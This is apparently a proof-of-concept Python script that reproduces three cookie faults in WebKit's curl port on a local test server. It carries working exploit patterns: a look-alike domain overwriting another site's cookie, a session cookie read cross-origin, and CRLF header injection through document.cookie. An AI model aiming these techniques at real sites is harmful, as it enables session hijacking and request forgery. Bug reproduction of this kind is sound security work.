#!/usr/bin/env python3
"""Three cookie faults of WebKit's curl network code, each on one address.

Needs three names for this machine, in /etc/hosts or C:\\Windows\\System32\\drivers\\etc\\hosts:

    127.0.0.1  shop.test shop.te other.test

Start it (python3 repro.py), open the three addresses in a browser built on a curl port, and read the page.
Every page says what a correct browser shows and what this one did.

    http://shop.test:8000/1   a site changes the cookie of a site whose name begins with its own
    http://shop.test:8000/2   a request without credentials carries cookies, and another site reads the answer
    http://shop.test:8000/3   a script writes a header line of its own into requests
"""
import http.server, json, sys

PORT = 8000
VICTIM, PREFIX, OTHER = (f"http://{name}:{PORT}" for name in ("shop.test", "shop.te", "other.test"))

PAGE = """<!doctype html><meta charset=utf-8><title>working...</title><h1>Fault %(n)s</h1><p id=o>working</p><script>
const say = (ok, saw) => { document.title = (ok ? "correct: " : "FAULT: ") + saw; o.textContent = document.title; };
%(script)s
</script>"""

PAGES = {
    "/1/show": ("1", """fetch("/cookies").then(r => r.text()).then(t => say(t.includes("guard=own"), "shop.test receives " + (t || "no cookie")));"""),
    "/2/read": ("2", """fetch("%s/cookies").then(r => r.text()).then(t => say(!t.includes("session"), "other.test read " + (t || "an answer without cookies")), e => say(true, "nothing: " + e));""" % VICTIM),
    "/3": ("3", """document.cookie = "a=1\\r\\nX-Planted: yes"; fetch("/planted").then(r => r.text()).then(t => say(t == "none", "the request had X-Planted: " + t));"""),
}


class Handler(http.server.BaseHTTPRequestHandler):
    def answer(self, status, headers, body="", kind="text/plain; charset=utf-8"):
        data = body.encode()
        self.send_response(status)
        for name, value in headers:
            self.send_header(name, value)
        self.send_header("Content-Type", kind)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        path = self.path
        if path == "/1":      # the site's own cookie, then a visit to the site with the shorter name
            self.answer(302, [("Set-Cookie", "guard=own; Domain=shop.test; Path=/"), ("Location", PREFIX + "/1/attack")])
        elif path == "/1/attack":
            self.answer(302, [("Set-Cookie", "guard=planted; Domain=shop.test; Path=/"), ("Location", VICTIM + "/1/show")])
        elif path == "/2":    # the user signs in at one site and then visits another
            self.answer(302, [("Set-Cookie", "session=secret; Path=/; SameSite=None"), ("Location", OTHER + "/2/read")])
        elif path == "/cookies":
            self.answer(200, [("Access-Control-Allow-Origin", "*")], self.headers.get("Cookie") or "")
        elif path == "/planted":
            self.answer(200, [], self.headers.get("X-Planted") or "none")
        elif path in PAGES:
            number, script = PAGES[path]
            self.answer(200, [], PAGE % {"n": number, "script": script}, "text/html; charset=utf-8")
        else:
            self.answer(404, [], "no such page")

    def log_message(self, form, *args):
        sys.stderr.write("%s %s  Cookie: %s\n" % (self.headers.get("Host"), form % args, json.dumps(self.headers.get("Cookie"))))


class Server(http.server.ThreadingHTTPServer):
    def server_bind(self):  # without asking for the address's name, which can take seconds
        self.socket.setsockopt(__import__("socket").SOL_SOCKET, __import__("socket").SO_REUSEADDR, 1)
        self.socket.bind(self.server_address)
        self.server_name, self.server_port = "localhost", PORT


if __name__ == "__main__":
    print(__doc__)
    Server(("127.0.0.1", PORT), Handler).serve_forever()
